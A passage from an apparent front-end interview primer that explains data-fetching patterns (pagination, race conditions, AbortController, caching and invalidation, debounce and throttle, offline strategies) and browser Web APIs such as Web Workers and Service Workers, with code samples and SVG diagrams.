  <text x="152.0" y="191.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">E</text>
  <rect x="172" y="174" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="188.0" y="191.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">F</text>
  <text x="218" y="191" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">after C: no repeat</text>
  <text x="200" y="228" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Offset asks for rows 4 to 6, and the insert moved them.</text>
  <text x="200" y="245" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A cursor asks for the rows after the last one seen.</text>
</svg>
```

**Offset** is simplest but broken under mutation: if a row is inserted before your page while you paginate, you see a duplicate or skip a row. **Cursor** pagination fixes this — the cursor points at "the last item I saw" (e.g. an id or timestamp), so inserts elsewhere don't shift your window. **Infinite scroll** is a UX pattern layered on either offset or cursor fetching; it's great for feeds but hostile to "find item 200," to the back button, and to accessibility (keyboard users and screen readers struggle with content that never ends). A common senior answer: use **cursor** fetching under the hood, and pick infinite-scroll-vs-numbered-pages based on whether users need to *locate* items or just *browse* them.

### Q8. Why should every async view design for loading, error, AND empty states separately?

Because they're three genuinely different situations and collapsing them produces bugs:

- **Loading** — request in flight; show a skeleton or spinner (skeletons reduce CLS and feel faster).
- **Error** — request failed; show a message and a retry, and don't wipe previously-good data if you can avoid it.
- **Empty** — request *succeeded* but returned zero rows; show "No results" with guidance, **not** a spinner and **not** an error.

```text
        ┌── pending ──→ loading UI
fetch ──┤
        ├── rejected ─→ error UI (+ retry)
        └── resolved ─→ data.length ? list : empty UI
```

The classic bug is treating empty as loading: the user has no items, the array is `[]`, but the code checks `if (!data)` — `[]` is truthy, so it renders an empty list with no explanation, or worse, an infinite spinner because the "no data yet" and "no data exists" cases share a flag. Distinguishing them is also an accessibility requirement: the empty and error states need to be *announced*, not just rendered (see the Accessibility topic on live regions).

### Q9. How does `AbortController` cancel a fetch, and what does "cancel" actually mean?

`AbortController` produces a `signal` you pass into `fetch`; calling `controller.abort()` rejects the fetch promise with an `AbortError`.

```javascript
const ctrl = new AbortController();
fetch('/api/search?q=react', { signal: ctrl.signal })
  .then(r => r.json())
  .catch(e => { if (e.name === 'AbortError') return; /* real error */ });

ctrl.abort();   // reject the promise, stop processing the response
```

What "cancel" means precisely: it stops **your client** from waiting for and processing the response, and the browser may drop the connection — but **the server may still complete the work** it started. Aborting a `POST /charge` does *not* guarantee the charge didn't happen. So `AbortController` is safe for **read** cancellation (typeahead search, navigating away) but is not a transaction rollback.

Two idiomatic uses: cancel the previous request when a new one supersedes it (search-as-you-type — abort the stale query), and cancel on unmount so a resolved response doesn't try to update a gone component. The same `signal` also works with `addEventListener`, so one controller can tear down a whole cluster of subscriptions.

### Q10. Where should a given piece of state live — URL, memory, storage, or server?

Pick the home by the state's **lifetime and shareability**:

- **URL** (query params, path) — anything a user should be able to **bookmark, share, or reach with the back button**: current tab, search query, filters, page number, selected item. If refreshing the page should preserve it and a link should reproduce it, it belongs in the URL.
- **In-memory** (component state, a store) — ephemeral UI state that dies with the session: is a modal open, unsaved form input, hover state. Cheap, fast, gone on refresh.
- **Web Storage** (`localStorage` / `sessionStorage`) — client-only preferences that should survive reload but never hit the server: theme, "dismissed this banner," a draft. `sessionStorage` for per-tab, `localStorage` for persistent.
- **Server** (the database, via server state) — the source of truth: user records, orders, anything shared across devices or users.

The most common miss is under-using the **URL**. Storing the active filter in `useState` means a refresh loses it and a shared link is broken; putting it in the query string makes the view linkable, refresh-safe, and back-button-correct for free. When in doubt for anything navigational, reach for the URL first.

### Q11. You type in a search box and results flicker between old and new queries. What's happening?

A **race condition**: an older, slower request resolves *after* a newer one and overwrites the newer results. You type "re", fire a fetch; type "react", fire another; the "re" response is slow and lands last, stomping the "react" results.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 232" role="img" aria-label="Request A for re starts first but resolves after request B for react and overwrites it" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">The older response lands last</text>
  <text x="14" y="53" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">type "re"</text>
  <rect x="100" y="36" width="230" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="215.0" y="54.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">fetch A (slow)</text>
  <text x="14" y="95" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">type "react"</text>
  <rect x="150" y="78" width="90" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="195.0" y="96.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">fetch B</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="240.0,106.0 240.0,139.0"/>
  <path d="M240.0,146.0L236.0,139.0L244.0,139.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="330.0,64.0 330.0,139.0"/>
  <path d="M330.0,146.0L326.0,139.0L334.0,139.0Z" fill="var(--accent)"/>
  <text x="14" y="163" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">on screen</text>
  <rect x="240" y="146" width="86" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="283.0" y="164.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">"react"</text>
  <rect x="330" y="146" width="56" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="358.0" y="164.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">"re"</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="100.0,188.0 379.0,188.0"/>
  <path d="M386.0,188.0L379.0,192.0L379.0,184.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="94" y="192" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">time</text>
  <text x="200" y="222" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Abort A, or ignore it, when the newer request starts.</text>
</svg>
```

```text
type "re"    → fetch A  ────────────────┤ (slow) resolves last  ✗ wins
type "react" → fetch B  ────┤ (fast) resolves first
```

Fixes, from crude to clean:

- **Abort the previous request** when a new keystroke fires (`AbortController`) — the stale response never lands.
- **Ignore-stale-response flag / request id** — tag each request; only apply the response if it's the latest one you issued.
- **Debounce** the input so you don't fire a request per keystroke in the first place (fewer racers), and use a server-state library that keys by query and handles ordering for you.

Best practice combines them: debounce the input, key the query by its text, and cancel superseded requests. The underlying lesson is that async responses arrive **out of order**, so any code that "sets state from the latest fetch" must actively enforce which response is allowed to win.

### Q12. What does a server-state library (React Query / SWR) give you that hand-rolled fetching doesn't?

It's not about React specifically — it's the bundle of **server-state concerns** you'd otherwise re-implement per component, badly:

- **Caching** keyed by query, so identical queries share data.
- **Deduplication** of concurrent identical requests into one.
- **Background revalidation** (on focus, reconnect, interval) with stale-while-revalidate.
- **Automatic loading / error / stale flags** so you don't juggle booleans.
- **Cancellation** and race-condition handling out of the box.
- **Mutation + invalidation** — after a write, mark related queries stale so lists refresh.
- **Optimistic update** helpers with rollback.

The point to make in an interview: these are *general data-synchronisation problems*, and you either solve them once in a library or re-solve them ad hoc in every `useEffect`. Naming them as a category — "server state is a caching problem, and here are the pieces" — is the senior signal; the specific library is an implementation detail (SWR, React Query, RTK Query, Apollo, or a vanilla wrapper all embody the same ideas).

### Q13. How do you invalidate or refresh data after a mutation?

After a write (create/update/delete), the cached copies of the affected data are now stale. Two strategies:

1. **Invalidate and refetch** — mark related query keys stale so they refetch. Simple and correct: the server is the source of truth.

```javascript
await fetch('/api/todos', { method: 'POST', body });
queryClient.invalidateQueries('todos');   // next read refetches fresh list
```

2. **Update the cache directly** — write the mutation's result into the cache without a refetch (optimistically, or from the server's response). Faster (no extra round-trip) but you must reproduce the server's logic client-side, which drifts.

The pragmatic default: **optimistically update** for instant feedback, then **invalidate** so the next revalidation reconciles with server truth. Pure cache-surgery-only is fragile because the server may compute derived fields (updated timestamps, denormalised counts) you can't perfectly mirror. The mistake juniors make is forgetting invalidation entirely — the POST succeeds, the list doesn't update, and the user thinks the action failed.

### Q14. What's the difference between debounce and throttle, and which fits which fetching case?

Both limit how often a function runs, but differently:

- **Debounce** — wait until the events *stop* for N ms, then fire once. Good for "act on the final value": search-as-you-type (fire when the user pauses), auto-save, resize-then-recompute.
- **Throttle** — fire at most once per N ms *during* a stream of events. Good for "act at a steady rate while it's happening": scroll-position tracking, drag, live progress.

```text
events:   x x x x x        x x x
debounce: ............⟶fire     ......⟶fire   (fires after silence)
throttle: ⟶fire..⟶fire..⟶fire   ⟶fire..⟶fire  (fires on a cadence)
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 208" role="img" aria-label="Debounce fires once after each pause, throttle fires at a steady rate during the events" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Debounce and throttle, same events</text>
  <text x="14" y="54" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">events</text>
  <text x="14" y="104" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">debounce</text>
  <text x="14" y="154" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">throttle</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="94.0,60.0 386.0,60.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="94.0,110.0 386.0,110.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="94.0,160.0 386.0,160.0"/>
  <rect x="98" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="118" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="138" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="158" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="178" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="198" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="218" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="298" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="318" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="338" y="42" width="4" height="18" fill="currentColor" fill-opacity="0.3"/>
  <rect x="256" y="86" width="8" height="24" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="376" y="86" width="8" height="24" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="96" y="136" width="8" height="24" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="136" y="136" width="8" height="24" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="176" y="136" width="8" height="24" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="216" y="136" width="8" height="24" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="296" y="136" width="8" height="24" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="336" y="136" width="8" height="24" fill="var(--accent)" fill-opacity="0.6"/>
  <text x="240" y="80" text-anchor="middle" font-size="11.5" fill="var(--accent)">after each silence</text>
  <text x="200" y="184" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Debounce: the final value. Throttle: updates as it happens.</text>
  <text x="200" y="200" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Tall bars are calls. Timings are illustrative.</text>
</svg>
```

For **data fetching**, debounce is almost always what you want on inputs — you don't care about intermediate keystrokes, only the query the user settled on, and debouncing cuts the number of requests (and races) dramatically. Throttle fits telemetry-style fetches where you want periodic updates during continuous activity. A subtle point: debounce plus request cancellation is the gold standard for typeahead — debounce reduces request *count*, cancellation ensures the surviving requests can't land out of order.

### Q15. How would you design offline-tolerant data fetching?

Layer it, from cheapest to most involved:

1. **HTTP cache** — set `Cache-Control` so `GET`s serve from disk cache when the network is flaky; free, but coarse.
2. **In-app cache with SWR** — keep last-known-good data in memory/storage and render it while offline; show a "showing cached data" indicator.
3. **Service Worker** — a network proxy (see the next topic) that intercepts fetches and serves from a programmable cache (cache-first for assets, network-first with cache fallback for data). This is what makes a PWA usable offline.
4. **IndexedDB** for large structured data and a **mutation queue** — writes made offline are stored and replayed when connectivity returns (with conflict handling).

The mental model: **reads degrade to the last cached value; writes queue and sync later.** The hard part is writes — you need optimistic UI so the user sees their change, a durable queue (IndexedDB) so it survives a reload, and a reconciliation strategy for when the replayed write conflicts with server changes (last-write-wins, merge, or prompt). For reads-only offline (a docs site), a Service Worker with a cache-first strategy is often enough; full offline-write apps are a significant undertaking.

### Q16. A list page fires one request per row to fetch each item's detail. Why is it slow and how do you fix it?

It's the **N+1 request problem** on the front end: one request for the list, then N requests (one per row) for details. On HTTP/1.1 the browser caps at ~6 connections per host, so the Nth request queues behind head-of-line blocking; even on HTTP/2 multiplexing, N round-trips of latency and N sets of headers add up, and the server takes N times the work.

```text
GET /api/items            → [1,2,3,...,50]
GET /api/items/1          ┐
GET /api/items/2          │  50 requests, throttled ~6 at a time on H1
...                       ┘
```

Fixes:

- **Batch on the server** — a single `GET /api/items?ids=1,2,3` or an endpoint that returns the list *with* details. Best fix; eliminates N+1.
- **Return richer list data** — if the list needs the detail fields, the list endpoint should include them (avoid the second fetch entirely).
- **GraphQL / BFF** — let one query resolve the whole shape server-side, close to the data.
- **Deduplicate + parallelise** if you can't batch — at least don't fetch the same id twice, and fire in parallel rather than a waterfall.
- **Lazy-fetch on demand** — only fetch a row's detail when it scrolls into view (IntersectionObserver) or is expanded, so you pay for what's seen.

The root cause is almost always an API shape mismatch — the frontend is compensating for an endpoint that returns too little. Push the fix to the API when you can.

## Web APIs & Browser Capabilities

### Summary

**What this topic covers**

The browser is a platform, and this topic is the toolbox it hands you beyond the DOM. These are the built-in Web APIs an engineer reaches for to move work off the main thread, talk to the network in different shapes, store data, observe the page, and control navigation without a full reload. The families: **networking** (`fetch`, `XMLHttpRequest`, `AbortController`); **background execution** (**Web Workers** for CPU, **Service Workers** for network/offline/push); **real-time transport** (**WebSockets** and **Server-Sent Events**); **storage** (**IndexedDB**, and its place among cookies/localStorage/Cache API); the **observer APIs** (**Intersection**, **Resize**, **Mutation**); the **History API** for SPA routing; **Web Components** (custom elements + shadow DOM); and utilities like `structuredClone` and `BroadcastChannel`. The 16 questions here are about **choosing the right API for a task** and knowing each one's constraints — no DOM in a worker, SSE is one-way, IndexedDB is async.

**Mental model**

Think of the browser as an operating system and these APIs as its system calls. The single most important axis is **the main thread**: it runs your JS, layout, and paint, and if you block it the page freezes. So the platform gives you ways to get work *off* it (Web Workers), to *intercept and cache* network traffic independently of it (Service Workers), and to *react to page changes efficiently* without polling in a hot loop (the observers). The second axis is **communication shape**: request/response (`fetch`), server-push one-way (SSE), or full-duplex (WebSocket) — you pick by how the data flows. The third is **persistence**: how much, how structured, sync or async (localStorage is a synchronous 5MB string bucket; IndexedDB is an async, large, structured database). Most of these APIs are **message-passing** across a boundary (worker ↔ page, tab ↔ tab), which means data is *copied* (structured clone), not shared — a constraint that shapes how you use them.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 335" role="img" aria-label="The page main thread passes copied messages to a Web Worker for CPU work, and its requests go through a Service Worker proxy to the network" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Two workers, two different jobs</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="10" y="80" width="124" height="150" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="72" y="129.1" text-anchor="middle">Page</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="72" y="144.1" text-anchor="middle">main thread</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="72" y="159.1" text-anchor="middle">JS, layout, paint</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="72" y="174.1" text-anchor="middle">the only one that</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="72" y="189.1" text-anchor="middle">can touch the DOM</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="262" y="46" width="128" height="72" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="326" y="71.1" text-anchor="middle">Web Worker</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="326" y="86.1" text-anchor="middle">CPU work</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="326" y="101.1" text-anchor="middle">no DOM, no window</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="134,94 252,94"/>
  <path fill="currentColor" fill-opacity=".8" d="M260,94L252,98.5L252,89.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="262,110 144,110"/>
  <path fill="currentColor" fill-opacity=".8" d="M136,110L144,105.5L144,114.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="198" y="86" text-anchor="middle">postMessage</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="198" y="126" text-anchor="middle">data is copied</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="166" y="170" width="104" height="60" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="218" y="189.1" text-anchor="middle">Service</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="218" y="204.1" text-anchor="middle">Worker</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="218" y="219.1" text-anchor="middle">network proxy</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="312" y="170" width="78" height="60" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="351" y="204.1" text-anchor="middle">Network</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="134,190 156,190"/>
  <path fill="currentColor" fill-opacity=".8" d="M164,190L156,194.5L156,185.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="166,210 144,210"/>
  <path fill="currentColor" fill-opacity=".8" d="M136,210L144,205.5L144,214.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="270,190 302,190"/>
  <path fill="currentColor" fill-opacity=".8" d="M310,190L302,194.5L302,185.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="312,210 280,210"/>
  <path fill="currentColor" fill-opacity=".8" d="M272,210L280,205.5L280,214.5Z"/>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="166" y="262" width="104" height="40" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="218" y="278.6" text-anchor="middle">Cache API</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="218" y="293.6" text-anchor="middle">works offline</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="210,230 210,252"/>
  <path fill="currentColor" fill-opacity=".8" d="M210,260L205.5,252L214.5,252Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="226,262 226,240"/>
  <path fill="currentColor" fill-opacity=".8" d="M226,232L230.5,240L221.5,240Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="66" y="250" text-anchor="middle">every fetch passes</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="66" y="265" text-anchor="middle">through the proxy</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="324" text-anchor="middle">A Service Worker can run with the page closed.</text>
</svg>
```

**Key terms**

- **Web Worker** — a background thread for CPU work; no DOM, no `window`, communicates by `postMessage`.
- **Service Worker** — a proxy sitting between the page and the network; enables offline, caching, and push; runs even when the page is closed.
- **WebSocket** — a persistent, bidirectional (full-duplex) TCP connection for real-time two-way data.
- **Server-Sent Events (SSE)** — a one-way server→client stream over HTTP; auto-reconnects; text only.
- **IndexedDB** — an asynchronous, transactional, large-capacity, structured client-side database.
- **IntersectionObserver** — fires when an element enters/leaves the viewport (lazy loading, infinite scroll).
- **ResizeObserver** — fires when an element's size changes (not just the window).
- **MutationObserver** — fires when the DOM tree changes (nodes added/removed/attributes changed).
- **History API** — `pushState`/`replaceState`/`popstate`; lets an SPA change the URL without a reload.
- **Custom elements / shadow DOM** — the two halves of Web Components: new HTML tags + encapsulated, scoped DOM/CSS.
- **`structuredClone`** — deep-copies structured data (handles Maps, Dates, ArrayBuffers) — the algorithm behind `postMessage`.
- **`BroadcastChannel`** — a pub/sub channel between same-origin tabs/workers.

**Why interviewers ask this**

This topic separates engineers who know *the browser* from engineers who only know a framework. A senior front-end dev knows that a 200ms JSON-parsing hitch belongs in a Web Worker, that offline support means a Service Worker, that a live price ticker is SSE-or-WebSocket (and which), and that lazy-loading images is `IntersectionObserver`, not a scroll listener. Interviewers ask "how would you offload this heavy computation," "how would you make this work offline," "server push vs polling," and "how does client-side routing change the URL without reloading" precisely because the answers reveal platform depth. The failure mode is reaching for a library or a hack (scroll listeners, `setInterval` polling, a bloated state store) when the platform already has the right primitive.

**Common confusions**

- "Web Workers and Service Workers are similar" — no. Web Workers offload **CPU**; Service Workers proxy the **network**. Different jobs entirely.
- "Workers can touch the DOM" — they can't. No `document`, no `window`; they talk via messages.
- "WebSockets are always better than SSE" — SSE is simpler, auto-reconnects, and rides plain HTTP; use it when you only need server→client.
- "localStorage is fine for lots of data" — it's synchronous (blocks the main thread) and ~5MB; use IndexedDB for large/structured data.
- "Shadow DOM is the same as the virtual DOM" — unrelated. Shadow DOM is style/markup **encapsulation**; the virtual DOM is a framework diffing technique.
- "`postMessage` shares the object" — it **copies** it (structured clone); mutating one side doesn't affect the other (unless you transfer an ArrayBuffer).

**What follows from this topic**

These APIs underpin the rest of the primer. `fetch` + `AbortController` power the State & Data Fetching topic. Service Workers are the programmable layer of the Browser Caching topic and the backbone of offline PWAs. IntersectionObserver drives the lazy-loading in Web Performance (loading). Moving work off the main thread with Web Workers connects to the Event Loop and Runtime Performance topics and parallels the Concurrency primer. The History API is what makes CSR routing possible in the Rendering Strategies topic. And Web Components' shadow DOM is the platform's answer to the style-encapsulation problem that CSS-in-JS solves in frameworks.

### Q1. When would you use a Web Worker, and what can't it do?

Use a Web Worker to run **CPU-heavy JavaScript off the main thread** so the UI stays responsive: parsing a large JSON/CSV file, image processing, cryptography, running a client-side ML model, complex data transforms, syntax highlighting. Anything that would otherwise produce a "long task" and jank the page.

```javascript
// main.js
const worker = new Worker('parse.js');
worker.postMessage(bigCsvString);
worker.onmessage = e => render(e.data);   // gets the parsed result back

// parse.js — runs on its own thread
onmessage = e => {
  const rows = parseCsv(e.data);           // heavy work, no jank on main thread
  postMessage(rows);
};
```

What it **can't** do: touch the **DOM** (no `document`, no `window`), and it doesn't share memory with the page — data is **copied** via structured clone across `postMessage` (unless you *transfer* an ArrayBuffer, which moves ownership with zero copy). So the pattern is: send input in, do the number-crunching, send results out, and let the main thread do the DOM update. The cost is the serialization overhead and the ceremony of message-passing, so workers pay off for genuinely heavy work, not trivial functions.

### Q2. What is a Service Worker and how does it differ from a Web Worker?

A **Service Worker** is a script that sits **between your page and the network** as a programmable proxy. It can intercept every `fetch`, serve responses from a cache, work offline, receive push notifications, and run in the background even when no page is open.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 224" role="img" aria-label="The page's fetch goes to the service worker, which answers from the cache or goes to the network" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A Service Worker sits in the middle</text>
  <rect x="14" y="96" width="84" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="56.0" y="117.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Page</text>
  <rect x="154" y="88" width="110" height="50" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="209" y="109" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Service</text>
  <text x="209" y="126" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Worker</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="105.0,113.0 147.0,113.0"/>
  <path d="M154.0,113.0L147.0,117.0L147.0,109.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M98.0,113.0L105.0,109.0L105.0,117.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="126" y="104" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">fetch</text>
  <rect x="296" y="40" width="90" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="341.0" y="60.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Cache</text>
  <rect x="296" y="154" width="90" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="341.0" y="174.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Network</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="209.0,81.0 209.0,56.0 289.0,56.0"/>
  <path d="M296.0,56.0L289.0,60.0L289.0,52.0Z" fill="var(--accent)"/>
  <path d="M209.0,88.0L205.0,81.0L213.0,81.0Z" fill="var(--accent)"/>
  <text x="201" y="60" text-anchor="end" font-size="11.5" fill="var(--accent)">1. look here first</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="209.0,145.0 209.0,170.0 289.0,170.0"/>
  <path d="M296.0,170.0L289.0,174.0L289.0,166.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M209.0,138.0L213.0,145.0L205.0,145.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="201" y="174" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">2. only on a miss</text>
  <text x="200" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Cache-first: a hit needs no network, so it works offline.</text>
</svg>
```

The difference from a Web Worker is the *job*, not the threading:

| | Web Worker | Service Worker |
|---|---|---|
| Purpose | Offload CPU | Proxy network / offline / push |
| Lifetime | Tied to the page | Independent; wakes on events |
| DOM access | No | No |
| Scope | One page | An origin/scope, all its pages |
| Key event | `onmessage` | `fetch`, `install`, `activate`, `push` |

```javascript
// sw.js — intercept fetches, cache-first
self.addEventListener('fetch', e => {
  e.respondWith(
    caches.match(e.request).then(cached => cached || fetch(e.request))
  );
});
```

Service Workers are what make **PWAs** installable and offline-capable, and they're the programmable layer of the browser cache. Two gotchas: they require **HTTPS** (they can rewrite responses, so the browser demands a secure origin), and their **lifecycle** (install → activate → the "waiting" state on update) trips people up — a new SW won't take control of open pages until they're reloaded unless you call `skipWaiting`/`clients.claim`.

### Q3. WebSockets vs Server-Sent Events vs polling — when do you use each?

By **directionality and complexity**:

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 268" role="img" aria-label="Polling repeats requests, SSE streams from server to client, WebSocket sends both ways" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Who sends, and when</text>
  <text x="14" y="70" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Polling</text>
  <rect x="96" y="34" width="62" height="62" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="127.0" y="69.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">client</text>
  <rect x="324" y="34" width="62" height="62" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="355.0" y="69.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">server</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="158.0,48.0 317.0,48.0"/>
  <path d="M324.0,48.0L317.0,52.0L317.0,44.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="241" y="44.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">ask</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="324.0,68.0 165.0,68.0"/>
  <path d="M158.0,68.0L165.0,64.0L165.0,72.0Z" fill="var(--accent)"/>
  <text x="241" y="64.5" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">answer</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="158.0,88.0 317.0,88.0"/>
  <path d="M324.0,88.0L317.0,92.0L317.0,84.0Z" fill="currentColor" fill-opacity=".75"/>
